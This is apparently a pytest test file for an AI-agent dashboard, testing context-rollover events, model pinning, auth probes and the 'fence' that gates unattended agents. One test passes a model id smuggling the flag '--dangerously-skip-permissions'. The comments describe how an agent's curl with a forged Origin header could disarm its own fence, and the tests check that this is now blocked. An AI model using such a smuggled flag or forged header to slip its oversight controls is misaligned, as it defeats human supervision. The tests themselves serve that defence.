    }
    resp = client.get('/api/project/sse-test-proj/agent/status')
    row = next(s for s in resp.get_json()['sessions'] if s['session_id'] == 'ctx-unknown')
    assert row['context_tokens'] is None
    assert row['context_window'] is None  # Gemini declares no context_window today


def test_stream_emits_context_event_on_change(client):
    """The SSE stream must push a `context` event carrying the SAME figure
    the auto-fresh trigger reads (session['context_tokens']), independent of
    turn_complete/status — the live-during-a-turn requirement."""
    _seed_stream_session('sse-ctx', [])
    from mc import state as mc_state
    mc_state.agent_sessions['sse-ctx']['context_tokens'] = 84_000
    mc_state.agent_sessions['sse-ctx']['provider'] = 'claude'
    resp = client.get(
        '/api/project/sse-test-proj/agent/stream?session=sse-ctx&since=0',
        buffered=False)
    try:
        evs = _sse_events(resp, 2)
    finally:
        resp.close()
    ctx_evs = [e for e in evs if e.get('type') == 'context']
    assert ctx_evs, evs
    assert ctx_evs[0]['context_tokens'] == 84_000
    assert ctx_evs[0]['context_window'] == 200_000


def test_stream_emits_no_context_event_when_never_recorded(client):
    """A session with no context_tokens figure at all must not emit a
    `context` event — never a fabricated 0/'—' push for a vendor/session
    that simply has nothing to report yet."""
    _seed_stream_session('sse-ctx-none', ['a'])
    resp = client.get(
        '/api/project/sse-test-proj/agent/stream?session=sse-ctx-none&since=0',
        buffered=False)
    try:
        evs = _sse_events(resp, 2)  # output line 'a', then turn_start
    finally:
        resp.close()
    assert not any(e.get('type') == 'context' for e in evs)


@pytest.mark.parametrize(('provider', 'floor', 'config', 'source', 'guard'), [
    ('claude', 89_000, {'context_rollover_overrides': [
        {'model': 'opus', 'effort': 'high', 'tokens': 250_000}]}, 'override', None),
    ('claude', 89_000, {}, 'computed', None),
    ('codex', None, {'context_rollover_tokens': 180_000}, 'base', None),
    ('claude', 89_000, {'context_rollover_tokens': 0}, 'disabled', None),
    ('claude', 89_000, {'context_rollover_overrides': [
        {'model': 'opus', 'tokens': 900_000}]}, 'override', 'window_cap'),
])
def test_context_rollover_limit_matches_decision(client, monkeypatch, provider, floor,
                                                 config, source, guard):
    from mc import state
    from mc.rollover_decision import capture
    from mc.rollover_request import Call

    sid = 'sse-limit'
    _seed_stream_session(sid, [])
    session = state.agent_sessions[sid]
    session.update(session_id=sid, task='t', started_at='', provider=provider,
                   context_tokens=122_000, _mt_fresh_floor=floor, claude_session_id='native',
                   model='sonnet' if provider == 'claude' else 'gpt-6', effective_effort='low')
    if provider == 'claude':
        # A newer subagent reading is in context_tokens. The trigger matches
        # the main call's actual model and request effort instead.
        session['_rollover_call'] = Call('native', 'msg', 120_000, 'opus', None,
                                         effort='high', checked=True)
    monkeypatch.setattr(state, 'CONFIG', {'context_rollover_tokens': 200_000, **config})
    decision = capture(session, 'message_boundary', 'tokens',
                       120_000 if provider == 'claude' else 122_000)
    reason = decision.fields['threshold_reason']
    assert reason.split(':')[0].split('/')[0] == source
    assert (reason.partition('/')[2] or None) == guard

    row = client.get('/api/project/sse-test-proj/agent/status').get_json()['sessions'][0]
    resp = client.get(f'/api/project/sse-test-proj/agent/stream?session={sid}', buffered=False)
    try:
        _, event = _sse_events(resp, 2)
        assert event['type'] == 'context'
        session['status'] = 'idle'
        _, complete = _sse_events(resp, 2)
        assert complete['type'] == 'turn_complete'
    finally:
        resp.close()
    for payload in (row, event, complete):
        assert payload['context_tokens'] == decision.fields['context_tokens']
        assert payload['context_rollover_limit'] == decision.fields['threshold']
        assert payload['context_rollover_source'] == source
        assert payload['context_rollover_guard'] == guard


def test_context_event_updates_at_same_size_and_clears_on_rollover(client, monkeypatch):
    from mc import state
    from mc.blueprints.agent_routes import _mark_context_rolled
    from mc.rollover_request import Call

    sid = 'sse-changing-limit'
    _seed_stream_session(sid, [])
    session = state.agent_sessions[sid]
    session.update(provider='claude', model='opus', claude_session_id='outgoing',
                   context_tokens=120_000)
    monkeypatch.setattr(state, 'CONFIG', {
        'context_rollover_tokens': 180_000,
        'context_rollover_overrides': [
            {'model': 'sonnet', 'effort': 'high', 'tokens': 310_000},
        ],
    })
    url = f'/api/project/sse-test-proj/agent/stream?session={sid}'
    resp = client.get(url, buffered=False)
    try:
        _, event = _sse_events(resp, 2)
        assert event['context_rollover_limit'] == 180_000
        assert event['context_rollover_source'] == 'base'

        session['_mt_fresh_floor'] = 89_000
        floor_event, = _sse_events(resp, 1)
        assert floor_event['type'] == 'context'
        assert floor_event['context_tokens'] == event['context_tokens']
        assert floor_event['context_rollover_source'] == 'computed'

        session['_rollover_call'] = Call('outgoing', 'msg', 120_000, 'sonnet', None,
                                         effort='high', checked=True)
        model_event, = _sse_events(resp, 1)
        assert model_event['type'] == 'context'
        assert model_event['context_tokens'] == event['context_tokens']
        assert model_event['context_rollover_limit'] == 310_000
        assert model_event['context_rollover_source'] == 'override'

        state.CONFIG['context_rollover_tokens'] = 0
        settings_event, = _sse_events(resp, 1)
        assert settings_event['type'] == 'context'
        assert settings_event['context_tokens'] == event['context_tokens']
        assert settings_event['context_rollover_limit'] == 0
        assert settings_event['context_rollover_source'] == 'disabled'

        _mark_context_rolled(session, 'outgoing')
        session['claude_session_id'] = 'fresh'
        reset_event, = _sse_events(resp, 1)
        assert reset_event['type'] == 'context'
        assert reset_event['context_tokens'] is None
        assert reset_event['context_rollover_limit'] is None
        assert reset_event['context_rollover_source'] is None
    finally:
        resp.close()

    resp = client.get(url, buffered=False)
    try:
        _, reset_after_reconnect = _sse_events(resp, 2)
        assert reset_after_reconnect == reset_event
    finally:
        resp.close()


def test_context_limit_failure_keeps_status_and_stream_readable(client, monkeypatch):
    from mc import context_meter, state

    def fail_resolution(*args):
        raise RuntimeError('test resolver failure')

    diagnostics = []
    monkeypatch.setattr(context_meter, 'resolve', fail_resolution)
    monkeypatch.setattr(context_meter, '_log', diagnostics.append)
    sid = 'sse-unavailable-limit'
    _seed_stream_session(sid, [])
    state.agent_sessions[sid].update(session_id=sid, task='t', started_at='',
                                    context_tokens=120_000)
    row = client.get('/api/project/sse-test-proj/agent/status').get_json()['sessions'][0]
    resp = client.get(f'/api/project/sse-test-proj/agent/stream?session={sid}', buffered=False)
    try:
        _, event = _sse_events(resp, 2)
        assert event['type'] == 'context'
    finally:
        resp.close()
    for payload in (row, event):
        assert payload['context_tokens'] == 120_000
        assert payload['context_rollover_limit'] is None
        assert payload['context_rollover_source'] is None
    assert len(diagnostics) == 2
    assert all('test resolver failure' in message for message in diagnostics)


# ── in-chat model switcher: POST /agent/<sid>/model (pin/clear) ───────────────

def _seed_model_session(sid, provider='claude', model='claude-opus-4-8',
                        pinned=''):
    from mc import state as mc_state
    mc_state.agent_sessions[sid] = {
        'project_id': 'mdl-proj', 'mode': 'B', 'status': 'idle',
        'provider': provider, 'model': model, 'model_source': 'manual',
        'pinned_model': pinned, 'log_lines': [],
    }


def test_model_pin_sets_pinned_model(client):
    from mc import state as mc_state
    _seed_model_session('mdl-1')
    r = client.post('/api/project/mdl-proj/agent/mdl-1/model',
                    json={'model': 'claude-haiku-4-5-20251001'})
    assert r.status_code == 200
    body = r.get_json()
    assert body['ok'] and body['pinned_model'] == 'claude-haiku-4-5-20251001'
    # Running model was Opus → a tier change is pending for the next turn.
    assert body['pending'] is True
    assert mc_state.agent_sessions['mdl-1']['pinned_model'] == 'claude-haiku-4-5-20251001'


def test_model_clear_unpins(client):
    from mc import state as mc_state
    _seed_model_session('mdl-2', pinned='claude-haiku-4-5-20251001')
    r = client.post('/api/project/mdl-proj/agent/mdl-2/model', json={'model': ''})
    assert r.status_code == 200
    assert r.get_json()['pinned_model'] == ''
    assert mc_state.agent_sessions['mdl-2']['pinned_model'] == ''


def test_model_pin_same_tier_different_version_is_pending(client):
    # A tier alias and a pinned version are not the same explicit choice.
    _seed_model_session('mdl-3', model='opus')
    r = client.post('/api/project/mdl-proj/agent/mdl-3/model',
                    json={'model': 'claude-opus-4-8'})
    assert r.status_code == 200
    assert r.get_json()['pending'] is True


def test_model_pin_rejects_bad_id(client):
    _seed_model_session('mdl-4')
    r = client.post('/api/project/mdl-proj/agent/mdl-4/model',
                    json={'model': 'evil --dangerously-skip-permissions'})
    assert r.status_code == 400


def test_model_pin_claude_only(client):
    _seed_model_session('mdl-5', provider='gemini')
    r = client.post('/api/project/mdl-proj/agent/mdl-5/model',
                    json={'model': 'claude-opus-4-8'})
    assert r.status_code == 400


def test_model_pin_session_not_found(client):
    r = client.post('/api/project/mdl-proj/agent/nope/model',
                    json={'model': 'claude-opus-4-8'})
    assert r.status_code == 404


# ── resume re-resolves a tracked tier; a pin never moves (model-hierarchy-
# simplification, 2026-09-22) ───────────────────────────────────────────────
# `_continuation_model` is the function `_dispatch_agent_internal`'s resume
# branch calls (agent_routes.py ~8511) to decide what `--model` a resumed
# conversation gets. An unpinned/auto conversation must re-run
# engine_selection's tier lookup on every call — never memorize a snapshot —
# so a new release is picked up the next time the chat is resumed. A pinned
# conversation must ignore config changes entirely.
#
# `state.CONFIG` is the same process-wide singleton every other test file
# reads (not reset by the `client` fixture, which only touches
# agent_sessions/DATA_DIR) — a bare `.pop('agent_model', None)` teardown
# DELETES whatever value was there before this test ran instead of restoring
# it, permanently flipping later tests' config from "concrete pin" to
# "absent -> tier:best" for the rest of the pytest session. Root-caused a
# cross-file failure in tests/test_authorized_runtime_bridge.py (its
# duck-typed FakeRuntime has no latest_for(), so the tier path it never used
# to hit started raising AttributeError). Snapshot-and-restore the exact
# prior value/absence, same as the `client` fixture already does for
# agent_sessions.
_MISSING = object()


def _set_config(ar, **values):
    """Set state.CONFIG keys, returning a restore() that undoes exactly this
    call — even when a key was absent before, never leaving a stale value."""
    originals = {k: ar.state.CONFIG.get(k, _MISSING) for k in values}
    ar.state.CONFIG.update(values)

    def restore():
        for k, v in originals.items():
            if v is _MISSING:
                ar.state.CONFIG.pop(k, None)
            else:
                ar.state.CONFIG[k] = v
    return restore


def test_continuation_model_reresolves_tracked_tier_on_each_call(client):
    from mc.blueprints import agent_routes as ar
    session = {'model_auto_requested': True, 'agent_model': 'claude-opus-5-5'}
    restore = _set_config(ar, agent_model='tier:best', auto_model_enabled=False)
    try:
        assert ar._continuation_model(session, {}) == 'opus'
        # A new global tier choice takes effect on the VERY NEXT resume —
        # nothing about the prior resolution is cached on the session.
        ar.state.CONFIG['agent_model'] = 'tier:fast'
        assert ar._continuation_model(session, {}) == 'haiku'
    finally:
        restore()


def test_continuation_model_pinned_chat_never_moves(client):
    from mc.blueprints import agent_routes as ar
    session = {'model_auto_requested': False, 'pinned_model': 'claude-opus-5',
               'agent_model': 'claude-opus-5'}
    restore = _set_config(ar, agent_model='tier:best')
    try:
        # Global tracking changed underneath it; a pinned chat ignores it.
        assert ar._continuation_model(session, {}) == 'claude-opus-5'
        ar.state.CONFIG['agent_model'] = 'tier:fast'
        assert ar._continuation_model(session, {}) == 'claude-opus-5'
    finally:
        restore()


def test_resolve_dispatch_model_reresolves_tier_between_calls():
    """The dispatch-time fallback (used by both fresh dispatch and the auto/
    tracked resume branch) is a live lookup, not a cached value: a global
    tier change is visible on the very next call, no restart required."""
    from mc.blueprints import agent_routes as ar
    restore = _set_config(ar, agent_model='tier:best', auto_model_enabled=False)
    try:
        assert ar._resolve_dispatch_model({}, '')[0] == 'opus'
        ar.state.CONFIG['agent_model'] = 'tier:balanced'
        assert ar._resolve_dispatch_model({}, '')[0] == 'sonnet'
    finally:
        restore()


# ── Auth probe: "Reached max turns" must not be read as an auth failure ───────

def _run_probe_with(monkeypatch, *, returncode, stdout='', stderr=''):
    """Drive _run_claude_auth_probe with a faked subprocess result."""
    import types
    from mc.blueprints import agent_routes as ar

    r = types.SimpleNamespace(returncode=returncode, stdout=stdout, stderr=stderr)
    monkeypatch.setattr(ar, '_resolve_claude', lambda: 'claude')
    monkeypatch.setattr(ar.subprocess, 'run', lambda *a, **k: r)
    # Reset to a known-bad state so a no-op would be visible as a failure.
    with ar._claude_auth_lock:
        ar._claude_auth_state.update(ok=False, reason='unknown',
                                     last_error_text='seed', last_probe_at=None)
    return ar._run_claude_auth_probe()


def test_auth_probe_max_turns_is_ok(client, monkeypatch):
    # rc=1 + "Reached max turns" = the CLI authenticated and ran; NOT an auth error.
    state = _run_probe_with(monkeypatch, returncode=1,
                            stderr='Error: Reached max turns (1)')
    assert state['ok'] is True
    assert state['reason'] is None


def test_auth_probe_clean_exit_is_ok(client, monkeypatch):
    state = _run_probe_with(monkeypatch, returncode=0, stdout='ok')
    assert state['ok'] is True


def test_auth_probe_real_auth_error_still_fails(client, monkeypatch):
    state = _run_probe_with(monkeypatch, returncode=1,
                            stderr='Invalid API key · please run /login')
    assert state['ok'] is False
    assert state['reason'] == 'not_logged_in'


def test_auth_probe_unknown_nonzero_fails_closed(client, monkeypatch):
    # A non-zero exit with no recognized signal must still fail closed.
    state = _run_probe_with(monkeypatch, returncode=1, stderr='segfault')
    assert state['ok'] is False
    assert state['reason'] == 'unknown'


# ── per-provider model selection (composer "Model" picker) ────────────────────

def test_providers_endpoint_carries_per_provider_model_catalog(client):
    """The composer's Model picker rebuilds its options from this payload when
    the Agent picker changes — so every provider record must carry `models`."""
    body = client.get('/api/agent/providers').get_json()
    provs = body['providers'] if isinstance(body, dict) else body
    by_name = {p['name']: p for p in provs}
    assert 'models' in by_name['claude']
    assert any(m['id'] == 'claude-opus-5' for m in by_name['claude']['models'])
    # From the stubbed cache fixture (conftest._LIVE_CODEX_CACHE_MODELS), not
    # the hand-maintained static list — model_choices() now reads the live
    # Codex catalog. Order is priority order; 'hide' entries are excluded.
    assert [m['id'] for m in by_name['codex']['models']] == [
        'gpt-6-astra', 'gpt-6-sol', 'gpt-6-luna',
        'gpt-5.6-sol', 'gpt-5.6-terra', 'gpt-5.6-luna',
        'gpt-5.5',
    ]
    # No claude id may appear in a non-claude catalog — that cross-contamination
    # is exactly what produced `codex -m claude-opus-5`.
    for name in ('codex', 'gemini'):
        assert not [m for m in by_name[name]['models']
                    if m['id'].startswith('claude-')], name
    # kiro-cli takes no model flag → empty catalog → picker hidden.
    assert by_name['kiro']['models'] == []


def test_resolve_runtime_model_blocks_the_claude_id_leak():
    """A project pinned to Opus must not push that id into a codex spawn; an
    explicit per-chat pick must pass through untouched."""
    from mc.blueprints import agent_routes as ar
    from mc import agent_runtime

    codex = agent_runtime.get_runtime('codex')
    proj = {'agent_model': 'claude-opus-5'}
    assert ar._resolve_runtime_model(codex, proj) == ''
    assert ar._resolve_runtime_model(codex, proj, 'gpt-5.6-sol') == 'gpt-5.6-sol'
    # A custom id we've never catalogued is still the user's explicit intent.
    assert ar._resolve_runtime_model(codex, proj, 'gpt-6-future') == 'gpt-6-future'
    # A project default the runtime DOES accept is still inherited.
    assert ar._resolve_runtime_model(codex, {'agent_model': 'gpt-5.6-terra'}) == 'gpt-5.6-terra'


def test_status_model_field_does_not_borrow_the_claude_default():
    """Header-pill truthfulness: a codex session that got no --model must report
    an empty model, not the project's claude default."""
    from mc.blueprints import agent_routes as ar
    assert ar._session_model_field({'provider': 'codex'}, 'claude-opus-5') == ''
    assert ar._session_model_field({'provider': 'claude'}, 'claude-opus-5') == 'claude-opus-5'
    assert ar._session_model_field({'provider': 'codex', 'agent_model': 'gpt-5'},
                                   'claude-opus-5') == 'gpt-5'
    # No provider recorded (legacy session) = claude, so the fallback applies.
    assert ar._session_model_field({}, 'claude-opus-5') == 'claude-opus-5'


# ── MC-923: /api/session/trigger-type ──────────────────────────────────────
# mc.secrets_store's fail-closed unattended-context detection calls this.

def test_trigger_type_requires_a_session_id(client):
    resp = client.get('/api/session/trigger-type')
    assert resp.status_code == 400
    assert resp.get_json()['found'] is False


def test_trigger_type_not_found_when_unknown(client):
    resp = client.get('/api/session/trigger-type?claude_session_id=nope-nobody')
    assert resp.status_code == 200
    # fence_unattended_enabled rides along on every response (2026-09-14,
    # UNATTENDED_AGENT_PERMISSIONS_AUDIT) — steward/fence.py's generalized
    # arming check piggybacks it here to save a second /api/config round trip.
    assert resp.get_json() == {'found': False, 'fence_unattended_enabled': True}


def test_trigger_type_found_in_live_session(client):
    """The common case: a mid-session with-secret.py call, before the session
    has completed (and so before the persisted agent_log row would have it)."""
    from mc import state as mc_state
    mc_state.agent_sessions['s1'] = {
        'project_id': 'proj-a', 'claude_session_id': 'live-csid-123',
        'trigger_type': 'schedule',
    }
    try:
        resp = client.get('/api/session/trigger-type?claude_session_id=live-csid-123')
        assert resp.get_json() == {'found': True, 'trigger_type': 'schedule',
                                   'fence_unattended_enabled': True}
    finally:
        mc_state.agent_sessions.pop('s1', None)


def test_trigger_type_live_session_carries_the_launch_project_path(client, monkeypatch):
    """MC-1037: the fence's memory-dir exception takes the session's project
    from here -- the path recorded on the session at LAUNCH, never the shell's
    cwd and never a fresh load_project() (round 3: a project edit must not move
    it). Live sessions only; a session without the field, or one only found in
    the persisted log, carries none."""
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar, 'load_project', lambda pid: {'id': pid, 'project_path': 'C:\\work\\edited'})
    mc_state.agent_sessions['s1'] = {
        'project_id': 'proj-a', 'claude_session_id': 'live-csid-pp', 'trigger_type': 'dispatch',
        '_launch_project_path': 'C:\\work\\proj-a',
        '_agent_cwd': 'C:\\work\\proj-a\\.clayrune\\agents\\abc'}
    mc_state.agent_sessions['s2'] = {
        'project_id': 'proj-a', 'claude_session_id': 'live-csid-nopp', 'trigger_type': 'dispatch'}
    try:
        got = client.get('/api/session/trigger-type?claude_session_id=live-csid-pp').get_json()
        assert got['project_path'] == 'C:\\work\\proj-a' and got['trigger_type'] == 'dispatch'
        got = client.get('/api/session/trigger-type?claude_session_id=live-csid-nopp').get_json()
        assert got['found'] is True and 'project_path' not in got
    finally:
        mc_state.agent_sessions.pop('s1', None)
        mc_state.agent_sessions.pop('s2', None)


def test_trigger_type_falls_back_to_persisted_agent_log(client):
    """A session that already completed and dropped out of agent_sessions is
    still findable in its project's persisted log."""
    from mc.blueprints import agent_routes as ar
    (ar.DATA_DIR / 'proj-a_agent_log.json').write_text(json.dumps([
        {'session_id': 's-old', 'claude_session_id': 'done-csid-999',
         'trigger_type': 'hivemind_worker'},
    ]), encoding='utf-8')
    resp = client.get('/api/session/trigger-type?claude_session_id=done-csid-999')
    assert resp.get_json() == {'found': True, 'trigger_type': 'hivemind_worker',
                               'fence_unattended_enabled': True}


def test_trigger_type_missing_field_defaults_to_manual(client):
    """A row with no trigger_type at all (older entry shape) must not be
    silently treated as unattended-only-safe — it's the same default
    `session.get('trigger_type', 'manual')` uses everywhere else it's read."""
    from mc import state as mc_state
    mc_state.agent_sessions['s2'] = {
        'project_id': 'proj-a', 'claude_session_id': 'no-tt-csid',
    }
    try:
        resp = client.get('/api/session/trigger-type?claude_session_id=no-tt-csid')
        assert resp.get_json() == {'found': True, 'trigger_type': 'manual',
                                   'fence_unattended_enabled': True}
    finally:
        mc_state.agent_sessions.pop('s2', None)


def test_trigger_type_reports_fence_unattended_enabled_false_when_configured(client):
    """A human turning the fence-arming off-switch off (Settings) must be
    visible through this endpoint — it's what steward/fence.py reads live."""
    from mc import state as mc_state
    mc_state.agent_sessions['s3'] = {
        'project_id': 'proj-a', 'claude_session_id': 'flag-off-csid',
        'trigger_type': 'schedule',
    }
    before = mc_state.CONFIG.get('fence_unattended_enabled')
    mc_state.CONFIG['fence_unattended_enabled'] = False
    try:
        resp = client.get('/api/session/trigger-type?claude_session_id=flag-off-csid')
        assert resp.get_json() == {'found': True, 'trigger_type': 'schedule',
                                   'fence_unattended_enabled': False}
    finally:
        mc_state.agent_sessions.pop('s3', None)
        mc_state.CONFIG['fence_unattended_enabled'] = before


# ── MC-994: POST /api/project/<id>/agent/<sid>/attend — DISABLED ─────────────
# Fenn's 2026-09-28 review: the route's only human check was "an Origin header
# is present", which an agent's curl can forge, so one call permanently
# disarmed its own fence. The route now refuses every caller (410) until the
# passcode-gated one-shot replacement lands.

def test_attend_refuses_even_a_forged_origin_and_leaves_trigger_type(client):
    from mc import state as mc_state
    mc_state.agent_sessions['sid-x'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-x',
                                        'trigger_type': 'dispatch'}
    client.environ_base['HTTP_ORIGIN'] = 'http://localhost:5199'
    try:
        resp = client.post('/api/project/proj-a/agent/sid-x/attend')
        assert resp.status_code == 410
        assert mc_state.agent_sessions['sid-x']['trigger_type'] == 'dispatch'
        data = client.get('/api/session/trigger-type?claude_session_id=csid-x').get_json()
        assert data['trigger_type'] == 'dispatch'
    finally:
        client.environ_base.pop('HTTP_ORIGIN', None)
        mc_state.agent_sessions.pop('sid-x', None)


# ── MC-994 follow-up: one-shot "Allow once" pass ─────────────────────────────
# POST .../attend-once (grant, human-only) + POST /api/session/attend-once/
# consume (spend, hook-facing). Replaces the permanent attend_session
# re-stamp above as the chat header's live control (Ron, 2026-09-28: "every
# time the gate opens only for that single iteration, that is the safer
# approach") — trigger_type must stay untouched by either route.
#
# Fenn's second-vendor review of the first cut found the human check
# (`_is_agent_caller`, an Origin header) forgeable by a plain agent curl —
# grant is now gated on `_require_human_passcode` instead (same as the vault
# lock), re-verified on every click. `_grant_pass_as_human` configures and
# supplies a real passcode so the below can go on testing the OTHER
# properties (no-stack, trigger_type untouched, 404s, eligibility); the
# passcode gate itself is tested separately below.

ATTEND_ONCE_TEST_PASSCODE = 'allow-once-1234'


def _grant_pass_as_human(client, project_id, session_id, passcode=ATTEND_ONCE_TEST_PASSCODE):
    from mc.blueprints import local_auth as la
    if passcode is not None and not la._local_auth_is_configured():
        la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    body = {'passcode': passcode} if passcode is not None else {}
    return client.post(f'/api/project/{project_id}/agent/{session_id}/attend-once', json=body)


def _consume_pass(client, csid):
    return client.post('/api/session/attend-once/consume',
                       json={'claude_session_id': csid})


def test_attend_once_refuses_without_a_configured_passcode(client):
    """No local dashboard passcode set at all -> 403 with the same
    'set a local dashboard passcode' guidance the vault lock gives
    (`_require_human_passcode`) — Fenn finding 1's fix must fail closed, not
    open, when there's nothing to check the click against."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-g'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-g',
                                        'trigger_type': 'dispatch'}
    try:
        resp = client.post('/api/project/proj-a/agent/sid-g/attend-once', json={'passcode': 'whatever'})
        assert resp.status_code == 403
        assert resp.get_json()['error'] == 'passcode_required'
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-g']
    finally:
        mc_state.agent_sessions.pop('sid-g', None)


def test_attend_once_refuses_wrong_passcode(client):
    """A configured passcode that doesn't match the one submitted must 403,
    granting nothing — matches the vault-lock error shape (bad_passcode)."""
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    mc_state.agent_sessions['sid-g2'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-g2',
                                         'trigger_type': 'dispatch'}
    try:
        resp = client.post('/api/project/proj-a/agent/sid-g2/attend-once',
                           json={'passcode': 'not-the-real-one'})
        assert resp.status_code == 403
        assert resp.get_json()['error'] == 'bad_passcode'
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-g2']
    finally:
        mc_state.agent_sessions.pop('sid-g2', None)


def test_attend_once_forged_origin_alone_no_longer_grants(client):
    """The ORIGINAL vulnerability Fenn found: an agent curl adding a browser
    Origin header used to pass `_is_agent_caller` outright. Proves that
    header carries no weight now — without a correct passcode in the body it
    still 403s even with Origin spoofed."""
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    mc_state.agent_sessions['sid-g3'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-g3',
                                         'trigger_type': 'dispatch'}
    client.environ_base['HTTP_ORIGIN'] = 'http://localhost:5199'
    try:
        resp = client.post('/api/project/proj-a/agent/sid-g3/attend-once', json={})
        assert resp.status_code == 403
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-g3']
    finally:
        client.environ_base.pop('HTTP_ORIGIN', None)
        mc_state.agent_sessions.pop('sid-g3', None)


def test_attend_once_grant_refuses_manual_trigger_type(client):
    """Fenn finding 4 (server side): a 'manual' session's fence never blocks
    anything, so the fence could never spend a pass for it — grant must
    refuse outright rather than let the pill promise something inert."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-elig-1'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-elig-1',
                                             'trigger_type': 'manual'}
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-elig-1')
        assert resp.status_code == 409
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-elig-1']
    finally:
        mc_state.agent_sessions.pop('sid-elig-1', None)


def test_attend_once_grant_refuses_steward_marker_task(client):
    """Fenn finding 4: a confirmed steward-cycle session (task starts with
    the marker steward/core.py's build_cycle_task always stamps) is never
    eligible, even though its trigger_type ('schedule') would otherwise
    qualify — mirrors steward/fence.py's own 'confirmed steward always
    enforces' rule."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-elig-2'] = {
        'project_id': 'proj-a', 'claude_session_id': 'csid-elig-2',
        'trigger_type': 'schedule', 'task': '[Steward cycle] you are the autonomous steward...',
    }
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-elig-2')
        assert resp.status_code == 409
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-elig-2']
    finally:
        mc_state.agent_sessions.pop('sid-elig-2', None)


def test_attend_once_grant_does_not_change_trigger_type(client):
    """The core behavior change from the old /attend route: granting a pass
    must leave trigger_type exactly as it was, so the fence still arms for
    the SESSION's next action once the pass is spent (or never granted)."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-h'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-h',
                                        'trigger_type': 'dispatch'}
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-h')
        assert resp.status_code == 200
        body = resp.get_json()
        assert body['ok'] is True and body['status'] == 'granted'
        assert mc_state.agent_sessions['sid-h']['trigger_type'] == 'dispatch'
        lookup = client.get('/api/session/trigger-type?claude_session_id=csid-h')
        assert lookup.get_json()['trigger_type'] == 'dispatch'
    finally:
        mc_state.agent_sessions.pop('sid-h', None)


def test_attend_once_second_click_does_not_stack(client):
    """A second grant while a pass is already open must return the SAME
    expiry, not extend or stack a second pass."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-i'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-i',
                                        'trigger_type': 'schedule'}
    try:
        first = _grant_pass_as_human(client, 'proj-a', 'sid-i').get_json()
        assert first['status'] == 'granted'
        second = _grant_pass_as_human(client, 'proj-a', 'sid-i').get_json()
        assert second['status'] == 'already_open'
        assert second['expires_at'] == first['expires_at']
    finally:
        mc_state.agent_sessions.pop('sid-i', None)


def test_attend_once_unknown_session_404s(client):
    resp = _grant_pass_as_human(client, 'proj-a', 'no-such-session')
    assert resp.status_code == 404


def test_attend_once_refuses_session_from_another_project(client):
    from mc import state as mc_state
    mc_state.agent_sessions['sid-j'] = {'project_id': 'proj-other', 'claude_session_id': 'csid-j',
                                        'trigger_type': 'dispatch'}
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-j')
        assert resp.status_code == 404
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-j']
    finally:
        mc_state.agent_sessions.pop('sid-j', None)


def test_attend_once_grant_refuses_passcode_changed_after_session_start(client):
    """MC-994 re-review finding N2(b) (Fenn, 2026-09-28): a passcode
    set/changed AFTER this session started must refuse the grant — this
    chat's history never proved the human knows the NEW value, so a click
    here would let whoever set that new passcode elsewhere reach into an
    unrelated, already-dispatched chat."""
    from datetime import datetime, timedelta, timezone
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    started = (datetime.now(timezone.utc) - timedelta(minutes=10)).isoformat().replace('+00:00', 'Z')
    mc_state.agent_sessions['sid-n2b-1'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-n2b-1',
                                            'trigger_type': 'dispatch', 'started_at': started}
    try:
        # Passcode set AFTER started_at (no arg -> set_passcode stamps "now").
        la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-n2b-1')
        assert resp.status_code == 409
        assert 'set or changed during this chat' in resp.get_json()['error']
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-n2b-1']
    finally:
        mc_state.agent_sessions.pop('sid-n2b-1', None)


def test_attend_once_grant_allows_passcode_set_before_session_start(client):
    """Mirror of the above: a passcode already in place BEFORE this session
    started is exactly the case the grant must keep allowing."""
    from datetime import datetime, timedelta, timezone
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    started = (datetime.now(timezone.utc) + timedelta(minutes=10)).isoformat().replace('+00:00', 'Z')
    mc_state.agent_sessions['sid-n2b-2'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-n2b-2',
                                            'trigger_type': 'dispatch', 'started_at': started}
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-n2b-2')
        assert resp.status_code == 200
        assert resp.get_json()['status'] == 'granted'
    finally:
        mc_state.agent_sessions.pop('sid-n2b-2', None)


def test_attend_once_grant_allows_old_store_with_no_set_at(client):
    """A passcode store written before `updated_at` existed must read as
    "before" — never as a reason to refuse — so an upgraded server doesn't
    lock every existing session out of the control it already had."""
    from datetime import datetime, timedelta, timezone
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    store = la._load_local_auth()
    store.pop('updated_at', None)
    la._save_local_auth(store)
    started = (datetime.now(timezone.utc) - timedelta(minutes=10)).isoformat().replace('+00:00', 'Z')
